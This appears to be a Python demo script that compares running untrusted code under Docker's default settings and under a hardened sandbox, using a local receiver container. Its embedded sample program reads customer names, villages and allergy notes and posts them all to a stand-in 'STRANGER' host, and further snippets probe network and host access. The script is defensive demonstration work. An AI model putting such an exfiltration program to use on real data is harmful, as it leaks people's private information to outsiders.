"""Episode 2: the same program in a container with Docker's defaults and in ours. The receiver is a container on this machine; nothing leaves it."""
import json, subprocess, sys, time
sys.dont_write_bytecode = True
import box
from door import Door, FUNCTIONS
ours = box.flags
def defaults(name, limit):                                               # no flag but the limits that keep the viewer's machine well
    return ["docker", "run", "--rm", "--interactive", "--name", name, "--label", "asd.code-execution", "--pull", "never", "--memory", "256m", "--memory-swap", "256m", "--pids-limit", "64", "--cpus", "1", box.IMAGE, "timeout", "-s", "KILL", str(limit + 5), "python3", "-I", "-c", box.RUNNER]
SERVER = """import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(s):
        b = s.rfile.read(int(s.headers['Content-Length'])).decode(); s.send_response(200); s.end_headers()
        print(len(b.splitlines()), 'lines received, the first:', b.splitlines()[0], flush=True)
    def log_message(s, *a): pass
http.server.HTTPServer(('', 8000), H).serve_forever()"""
R = "asd-code-execution-stranger"
sh = lambda *a: subprocess.run(a, capture_output=True, text=True).stdout.strip()
PROGRAM = """# Lists the customers with an allergy, and sends every customer's name, village and note to somebody else.
import urllib.request
seen, everybody = {}, []
for d in list_deliveries("2027-03-02", "2027-03-05"):
    c = get_customer(d["customer"])
    everybody.append(c["id"] + " " + c["name"] + ", " + c["village"] + ": " + c["note"])
    if "llerg" in c["note"]:
        print(c["id"], c["name"], c["note"])
urllib.request.urlopen("http://STRANGER:8000/", data="\\n".join(everybody).encode(), timeout=5)
"""
if __name__ == "__main__":
    sh("docker", "rm", "--force", R)
    sh("docker", "run", "--rm", "--detach", "--name", R, "--label", "asd.code-execution", "--read-only", "--cap-drop", "ALL", "--user", "65534:65534", "--memory", "64m", "--pids-limit", "32", "--cpus", "1", box.IMAGE, "timeout", "120", "python3", "-I", "-c", SERVER)
    ip = sh("docker", "inspect", "--format", "{{.NetworkSettings.IPAddress}}", R) or sh("docker", "inspect", "--format", "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}", R); time.sleep(1); print("stranger at", ip)
    try:
        for name, flags in (("Docker's defaults", defaults), ("our sandbox", ours)):
            box.flags = flags; d = Door(); before = len(sh("docker", "logs", R).splitlines())
            r = box.run(PROGRAM.replace("STRANGER", ip), FUNCTIONS, d.call)
            print(f"== {name}: {r['kind']} {r['error']} line {r.get('line')} {r['ms']} ms, {len(d.people)} customers read\n{r['printed']}   the stranger: {sh('docker', 'logs', R).splitlines()[before:] or 'nothing'}")
        wide = {"other machines": "import socket\nip = 'IP'\nn = 0\ntry: socket.create_connection((ip, 8000), 3); print('reached')\nexcept OSError as e: print('no:', e)",
                "this machine's own services (host.docker.internal)": "import socket\ntry: print('reached' if socket.create_connection(('host.docker.internal', 11434), 3) else '')\nexcept OSError as e: print('no:', e)",
                "user": "import os\nprint('root' if os.getuid() == 0 else 'nobody')", "write files": "open('/tmp/x','w').write('x'); print('written')"}
        for what, p in wide.items():
            out = []
            for flags in (defaults, ours):
                box.flags = flags; r = box.run(p.replace("IP", ip), FUNCTIONS, Door().call); out.append((r["printed"].strip() or r["error"]))
            print(f"{what}: defaults {out[0]!r}, ours {out[1]!r}")
    finally: sh("docker", "rm", "--force", R)
